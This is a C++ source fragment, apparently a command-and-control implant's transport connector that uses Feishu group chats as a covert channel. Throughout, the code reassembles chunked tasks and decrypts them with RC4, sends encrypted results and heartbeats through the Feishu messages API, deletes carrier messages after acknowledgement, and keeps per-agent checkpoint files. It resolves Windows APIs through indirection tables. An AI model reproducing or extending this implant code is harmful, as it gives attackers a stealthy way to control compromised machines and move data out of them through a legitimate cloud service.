	if(chunk_count==chunk_total){BYTE* data=NULL;ULONG size=0;if(!FinalizeChunkAssembly(&data,&size)){ResetChunkState();return FALSE;}if(recv_buffer)ApiWin->LocalFree(recv_buffer);recv_buffer=data;recv_size_val=size;ResetChunkState();FSGC_INFO("task reassembled msg=%s bytes=%lu",e->msg_id,size);}return TRUE;
}

void ConnectorFeishuGroupChat::ResetChunkState()
{
	if(chunk_temp_file!=INVALID_HANDLE_VALUE){ApiNt->NtClose(chunk_temp_file);chunk_temp_file=INVALID_HANDLE_VALUE;}if(chunk_temp_path){ApiWin->DeleteFileA(chunk_temp_path);ApiWin->LocalFree(chunk_temp_path);chunk_temp_path=NULL;}
	if(chunk_part_hashes){for(ULONG i=0;i<chunk_total;i++)if(chunk_part_hashes[i])ApiWin->LocalFree(chunk_part_hashes[i]);ApiWin->LocalFree(chunk_part_hashes);}if(chunk_object_ids){for(ULONG i=0;i<chunk_total;i++)if(chunk_object_ids[i])ApiWin->LocalFree(chunk_object_ids[i]);ApiWin->LocalFree(chunk_object_ids);}
	if(chunk_seen)ApiWin->LocalFree(chunk_seen);if(chunk_part_sizes)ApiWin->LocalFree(chunk_part_sizes);if(chunk_msg_id)ApiWin->LocalFree(chunk_msg_id);if(chunk_payload_sha256)ApiWin->LocalFree(chunk_payload_sha256);
	chunk_msg_id=NULL;chunk_payload_sha256=NULL;chunk_seen=NULL;chunk_part_sizes=NULL;chunk_part_hashes=NULL;chunk_object_ids=NULL;chunk_total=chunk_count=0;chunk_raw_stride=CHUNK_RAW_SIZE;chunk_payload_size=0;
}

BOOL ConnectorFeishuGroupChat::DeleteCarrier(const CHAR* message_id,BOOL known_delivered)
{
	if(!message_id)return FALSE;CHAR* encoded=TransportUrlEncode(message_id,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(!encoded)return FALSE;CHAR path[2048];ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/messages/%s",encoded);ApiWin->LocalFree(encoded);
	BYTE* response=NULL;ULONG size=0;DWORD status=0;if(!HttpRequest("DELETE",path,NULL,TRUE,&response,&size,&status,TRUE))return FALSE;
	if(status==404){if(response)ApiWin->LocalFree(response);return known_delivered;}if(!size){if(response)ApiWin->LocalFree(response);return status>=200&&status<300;}
	TransportJsonDocument* doc=TransportJsonParse(response,size,(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);ApiWin->LocalFree(response);if(!doc||!doc->Root){if(doc)TransportJsonFree(doc);return FALSE;}LONGLONG code=-1;TransportJsonObjectGetInt64(doc->Root,"code",&code);TransportJsonFree(doc);
	BOOL terminal=(status>=200&&status<300&&code==0)||(known_delivered&&(code==230050||code==230110||code==232009||code==230026||status==403));if(!terminal)FSGC_WARN("delete pending id=%s status=%lu code=%lld",message_id,status,code);return terminal;
}

BOOL ConnectorFeishuGroupChat::CommitPendingAck()
{
	if(!pending_ack_count)return TRUE;BOOL all=TRUE;for(ULONG i=0;i<pending_ack_count;i++){if(!pending_ack_ids[i])continue;if(DeleteCarrier(pending_ack_ids[i],TRUE)){RememberPhysical(pending_ack_ids[i]);ApiWin->LocalFree(pending_ack_ids[i]);pending_ack_ids[i]=NULL;}else all=FALSE;}
	if(all){ApiWin->LocalFree(pending_ack_ids);pending_ack_ids=NULL;pending_ack_count=0;SaveCheckpoint();}return all;
}

BOOL ConnectorFeishuGroupChat::SeenPhysical(const CHAR* id)
{
	if(!id)return FALSE;for(ULONG i=0;i<recent_physical_count;i++)if(TransportStringEqual(recent_physical_ids[i],id))return TRUE;return FALSE;
}
BOOL ConnectorFeishuGroupChat::SeenLogical(const CHAR* id)
{
	if(!id)return FALSE;for(ULONG i=0;i<recent_logical_count;i++)if(TransportStringEqual(recent_logical_ids[i],id))return TRUE;return FALSE;
}
void ConnectorFeishuGroupChat::RememberPhysical(const CHAR* id)
{
	if(!id||SeenPhysical(id)||!recent_physical_ids)return;if(recent_physical_count==FSGC_MAX_RECENT_IDS){ApiWin->LocalFree(recent_physical_ids[0]);memmove(recent_physical_ids,recent_physical_ids+1,(FSGC_MAX_RECENT_IDS-1)*sizeof(CHAR*));recent_physical_count--;}recent_physical_ids[recent_physical_count++]=TransportStringCopy(id,(TransportLocalAllocFn)ApiWin->LocalAlloc);SaveCheckpoint();
}
void ConnectorFeishuGroupChat::RememberLogical(const CHAR* id)
{
	if(!id||SeenLogical(id)||!recent_logical_ids)return;if(recent_logical_count==FSGC_MAX_RECENT_IDS){ApiWin->LocalFree(recent_logical_ids[0]);memmove(recent_logical_ids,recent_logical_ids+1,(FSGC_MAX_RECENT_IDS-1)*sizeof(CHAR*));recent_logical_count--;}recent_logical_ids[recent_logical_count++]=TransportStringCopy(id,(TransportLocalAllocFn)ApiWin->LocalAlloc);SaveCheckpoint();
}

BOOL ConnectorFeishuGroupChat::SaveCheckpoint()
{
	if(!agent_id_hex)return TRUE;CHAR finalPath[128],tempPath[128];ApiWin->snprintf(finalPath,sizeof(finalPath),"feishugroupchat_%s_checkpoint.json",agent_id_hex);ApiWin->snprintf(tempPath,sizeof(tempPath),"feishugroupchat_%s_checkpoint.tmp",agent_id_hex);
	ULONG cap=2*1024*1024;CHAR* out=(CHAR*)ApiWin->LocalAlloc(LPTR,cap);if(!out)return FALSE;ULONG n=0;CHAR number[64];BOOL ok=AppendRaw(out,cap,&n,"{\"v\":1,\"generation\":");ApiWin->snprintf(number,sizeof(number),"%lu",generation);ok=ok&&AppendRaw(out,cap,&n,number);
	#define CKSTR(key,value) do{ok=ok&&AppendRaw(out,cap,&n,",\"" key "\":\"");if(ok&&(value))ok=TransportJsonAppendEscaped(out,cap,&n,(value));ok=ok&&AppendRaw(out,cap,&n,"\"");}while(0)
	CKSTR("chat_id",chat_id);CKSTR("tenant_key",tenant_key);CKSTR("hello_message_id",hello_message_id);CKSTR("hello_logical_id",hello_logical_id);CKSTR("task_correlation_id",task_correlation_id);CKSTR("message_page_token",message_page_token);CKSTR("high_water_time",high_water_time);CKSTR("high_water_id",high_water_id);
	ok=ok&&AppendRaw(out,cap,&n,",\"physical\":[");ULONG start=recent_physical_count>512?recent_physical_count-512:0;for(ULONG i=start;i<recent_physical_count&&ok;i++){if(i>start)ok=AppendRaw(out,cap,&n,",");ok=ok&&AppendRaw(out,cap,&n,"\"")&&TransportJsonAppendEscaped(out,cap,&n,recent_physical_ids[i])&&AppendRaw(out,cap,&n,"\"");}
	ok=ok&&AppendRaw(out,cap,&n,"],\"logical\":[");start=recent_logical_count>512?recent_logical_count-512:0;for(ULONG i=start;i<recent_logical_count&&ok;i++){if(i>start)ok=AppendRaw(out,cap,&n,",");ok=ok&&AppendRaw(out,cap,&n,"\"")&&TransportJsonAppendEscaped(out,cap,&n,recent_logical_ids[i])&&AppendRaw(out,cap,&n,"\"");}
	ok=ok&&AppendRaw(out,cap,&n,"],\"pending_ack\":[");for(ULONG i=0;i<pending_ack_count&&ok;i++){if(i)ok=AppendRaw(out,cap,&n,",");ok=ok&&AppendRaw(out,cap,&n,"\"")&&TransportJsonAppendEscaped(out,cap,&n,pending_ack_ids[i])&&AppendRaw(out,cap,&n,"\"");}ok=ok&&AppendRaw(out,cap,&n,"]}");
	#undef CKSTR
	if(!ok){ApiWin->LocalFree(out);return FALSE;}HANDLE h=ApiWin->CreateFileA(tempPath,0x40000000,0x00000001,NULL,2,0x00000080,NULL);if(h==INVALID_HANDLE_VALUE){ApiWin->LocalFree(out);return FALSE;}DWORD written=0;ok=ApiWin->WriteFile(h,out,n,&written,NULL)&&written==n&&func->FlushFileBuffers(h);ApiNt->NtClose(h);ApiWin->LocalFree(out);if(!ok)return FALSE;return func->MoveFileExA(tempPath,finalPath,0x1|0x8);
}

BOOL ConnectorFeishuGroupChat::LoadCheckpoint()
{
	if(!agent_id_hex)return FALSE;CHAR path[128];ApiWin->snprintf(path,sizeof(path),"feishugroupchat_%s_checkpoint.json",agent_id_hex);HANDLE h=ApiWin->CreateFileA(path,0x80000000,0x00000001|0x00000002,NULL,3,0x00000080,NULL);if(h==INVALID_HANDLE_VALUE)return TRUE;
	LARGE_INTEGER length;if(!func->GetFileSizeEx(h,&length)||length.QuadPart<=0||length.QuadPart>2*1024*1024){ApiNt->NtClose(h);return FALSE;}ULONG size=(ULONG)length.QuadPart;BYTE* raw=(BYTE*)ApiWin->LocalAlloc(LPTR,size+1);if(!raw){ApiNt->NtClose(h);return FALSE;}ULONG used=0;while(used<size){DWORD got=0;if(!ApiWin->ReadFile(h,raw+used,size-used,&got,NULL)||!got){ApiWin->LocalFree(raw);ApiNt->NtClose(h);return FALSE;}used+=got;}ApiNt->NtClose(h);raw[size]=0;
	TransportJsonDocument* doc=TransportJsonParse(raw,size,(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);ApiWin->LocalFree(raw);if(!doc||!doc->Root){if(doc)TransportJsonFree(doc);return FALSE;}LONGLONG version=0,g=1;if(!TransportJsonObjectGetInt64(doc->Root,"v",&version)||version!=1){TransportJsonFree(doc);return FALSE;}TransportJsonObjectGetInt64(doc->Root,"generation",&g);if(g>0&&g<0x7fffffff)generation=(ULONG)g;
	#define LOADSTR(member,key) do{const CHAR* value=TransportJsonObjectGetString(doc->Root,key);if(value&&TransportStringLength(value)){if(member)ApiWin->LocalFree(member);member=TransportStringCopy(value,(TransportLocalAllocFn)ApiWin->LocalAlloc);}}while(0)
	LOADSTR(chat_id,"chat_id");LOADSTR(tenant_key,"tenant_key");LOADSTR(hello_message_id,"hello_message_id");LOADSTR(hello_logical_id,"hello_logical_id");LOADSTR(task_correlation_id,"task_correlation_id");LOADSTR(message_page_token,"message_page_token");LOADSTR(high_water_time,"high_water_time");LOADSTR(high_water_id,"high_water_id");
	TransportJsonValue* arrays[3]={TransportJsonObjectGet(doc->Root,"physical"),TransportJsonObjectGet(doc->Root,"logical"),TransportJsonObjectGet(doc->Root,"pending_ack")};
	for(ULONG a=0;a<3;a++){ULONG count=arrays[a]?TransportJsonArraySize(arrays[a]):0;if(count>512){TransportJsonFree(doc);return FALSE;}for(ULONG i=0;i<count;i++){const CHAR* value=TransportJsonGetString(TransportJsonArrayGet(arrays[a],i));if(!value)continue;CHAR* owned=TransportStringCopy(value,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(!owned)continue;if(a==0&&recent_physical_count<FSGC_MAX_RECENT_IDS)recent_physical_ids[recent_physical_count++]=owned;else if(a==1&&recent_logical_count<FSGC_MAX_RECENT_IDS)recent_logical_ids[recent_logical_count++]=owned;else if(a==2){if(!pending_ack_ids)pending_ack_ids=(CHAR**)ApiWin->LocalAlloc(LPTR,512*sizeof(CHAR*));if(pending_ack_ids&&pending_ack_count<512)pending_ack_ids[pending_ack_count++]=owned;else ApiWin->LocalFree(owned);}else ApiWin->LocalFree(owned);}}
	#undef LOADSTR
	TransportJsonFree(doc);return TRUE;
}

BOOL ConnectorFeishuGroupChat::WaitForConnection()
{
	if(connected)return TRUE;if(!agent_id_hex||!beat_data||!app_id||!app_secret)return FALSE;if(!LoadTransport())return FALSE;if(!EnsureAuthenticated())return FALSE;if(!ResolveRuntimeState())return FALSE;if(!ResolveOrCreateAgentOwnedResources())return FALSE;if(!VerifyAgentOwnedResources())return FALSE;if(!CommitPendingAck())FSGC_WARN("pending ACK retained for retry");if(!DoHandshake())return FALSE;connected=TRUE;return TRUE;
}
BOOL ConnectorFeishuGroupChat::IsConnected(){return connected;}

void ConnectorFeishuGroupChat::Disconnect()
{
	connected=FALSE;active_handshake=FALSE;RecvClear();ResetChunkState();
}

void ConnectorFeishuGroupChat::Exchange(BYTE* plainData,ULONG plainSize,BYTE* sessionKey)
{
	if(!connected||!sessionKey)return;if(plainSize>0){if(!plainData)return;EncryptRC4(plainData,plainSize,sessionKey,16);if(!SendResult(plainData,plainSize))FSGC_WARN("result send failed bytes=%lu",plainSize);}else if(!SendHeartbeat())FSGC_WARN("heartbeat send failed");
	if(!recv_buffer&&PollTasks()&&recv_buffer&&recv_size_val>0)DecryptRC4(recv_buffer,recv_size_val,sessionKey,16);
}
BYTE* ConnectorFeishuGroupChat::RecvData(){return recv_buffer;}
int ConnectorFeishuGroupChat::RecvSize(){return (int)recv_size_val;}
void ConnectorFeishuGroupChat::RecvClear()
{
	if(recv_buffer){ApiWin->LocalFree(recv_buffer);recv_buffer=NULL;}recv_size_val=0;if(pending_ack_count&&!CommitPendingAck())FSGC_WARN("task ACK remains pending count=%lu",pending_ack_count);
}
void ConnectorFeishuGroupChat::Sleep(HANDLE wakeupEvent,ULONG workingSleep,ULONG sleepDelay,ULONG jitter,BOOL hasOutput)
{
	if(workingSleep<poll_interval_sec)workingSleep=poll_interval_sec;Connector::Sleep(wakeupEvent,workingSleep,sleepDelay,jitter,hasOutput);
}

void ConnectorFeishuGroupChat::FreeOwnedState()
{
	CHAR** strings[]={&app_id,&app_secret,&access_token,&listener_id,&tenant_key,&agent_id_hex,&chat_id,&hello_message_id,&hello_logical_id,&task_correlation_id,&message_page_token,&high_water_time,&high_water_id};
	for(ULONG i=0;i<sizeof(strings)/sizeof(strings[0]);i++)if(*strings[i]){ApiWin->LocalFree(*strings[i]);*strings[i]=NULL;}
	if(beat_data){ApiWin->LocalFree(beat_data);beat_data=NULL;}beat_data_size=0;
	if(pending_ack_ids){for(ULONG i=0;i<pending_ack_count;i++)if(pending_ack_ids[i])ApiWin->LocalFree(pending_ack_ids[i]);ApiWin->LocalFree(pending_ack_ids);pending_ack_ids=NULL;}pending_ack_count=0;
	if(recent_physical_ids){for(ULONG i=0;i<recent_physical_count;i++)if(recent_physical_ids[i])ApiWin->LocalFree(recent_physical_ids[i]);ApiWin->LocalFree(recent_physical_ids);recent_physical_ids=NULL;}recent_physical_count=0;
	if(recent_logical_ids){for(ULONG i=0;i<recent_logical_count;i++)if(recent_logical_ids[i])ApiWin->LocalFree(recent_logical_ids[i]);ApiWin->LocalFree(recent_logical_ids);recent_logical_ids=NULL;}recent_logical_count=0;
	token_issued_ms=token_expiry_ms=0;
}

void ConnectorFeishuGroupChat::CloseConnector()
{
	connected=FALSE;active_handshake=FALSE;if(recv_buffer){ApiWin->LocalFree(recv_buffer);recv_buffer=NULL;}recv_size_val=0;ResetChunkState();FreeOwnedState();if(func){ApiWin->LocalFree(func);func=NULL;}
}

extern "C" Connector* CreateConnectorFeishuGroupChat(){return new ConnectorFeishuGroupChat();}
